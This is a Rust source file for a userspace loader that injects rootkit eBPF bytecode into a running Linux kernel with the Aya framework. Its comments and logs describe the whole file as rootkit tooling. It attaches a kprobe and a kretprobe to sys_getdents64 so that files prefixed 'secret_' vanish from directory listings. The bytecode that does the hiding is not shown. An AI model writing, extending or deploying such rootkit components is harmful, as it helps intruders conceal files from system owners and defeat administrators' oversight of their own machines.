// loader.rs — userspace loader that injects the rootkit eBPF bytecode
// into the running kernel using the Aya framework.
//
// usage: sudo ./loader <path-to-rootkit.bpf.o>
//
// the loader attaches a kprobe on sys_getdents64 entry (to capture args)
// and a kretprobe on sys_getdents64 return (to patch the buffer).
// it then blocks until ctrl-c, keeping the programs attached.

use anyhow::{Context, Result};
use aya::{
    include_bytes_aligned,
    programs::{KProbe, KRetProbe},
    Ebpf,
};
use aya_log::EbpfLogger;
use log::{info, warn};
use std::path::PathBuf;
use tokio::signal;

#[tokio::main]
async fn main() -> Result<()> {
    env_logger::init();

    // load the compiled ebpf object
    let path = std::env::args()
        .nth(1)
        .unwrap_or_else(|| "rootkit.bpf.o".to_string());

    info!("loading ebpf object from: {}", path);

    let obj_bytes = std::fs::read(&path)
        .with_context(|| format!("failed to read ebpf object: {}", path))?;

    let mut ebpf = Ebpf::load(&obj_bytes)
        .context("failed to load ebpf bytecode into kernel")?;

    // try to set up aya logging (non-fatal if it fails)
    if let Err(e) = EbpfLogger::init(&mut ebpf) {
        warn!("aya logger init failed (non-fatal): {}", e);
    }

    // attach kprobe on entry to getdents64
    let kprobe: &mut KProbe = ebpf
        .program_mut("kprobe_getdents64")
        .context("kprobe program not found in object")?
        .try_into()
        .context("failed to cast to KProbe")?;

    kprobe.load().context("failed to load kprobe program")?;
    kprobe
        .attach("sys_getdents64", 0)
        .context("failed to attach kprobe to sys_getdents64")?;

    info!("kprobe attached to sys_getdents64 entry");

    // attach kretprobe on return from getdents64
    let kretprobe: &mut KRetProbe = ebpf
        .program_mut("kretprobe_getdents64")
        .context("kretprobe program not found in object")?
        .try_into()
        .context("failed to cast to KRetProbe")?;

    kretprobe.load().context("failed to load kretprobe program")?;
    kretprobe
        .attach("sys_getdents64", 0)
        .context("failed to attach kretprobe to sys_getdents64")?;

    info!("kretprobe attached to sys_getdents64 return");
    info!("rootkit active. files with prefix 'secret_' are now hidden.");
    info!("press ctrl-c to detach and exit.");

    // block until sigint
    signal::ctrl_c().await?;
    info!("detaching. files are visible again.");

    Ok(())
}
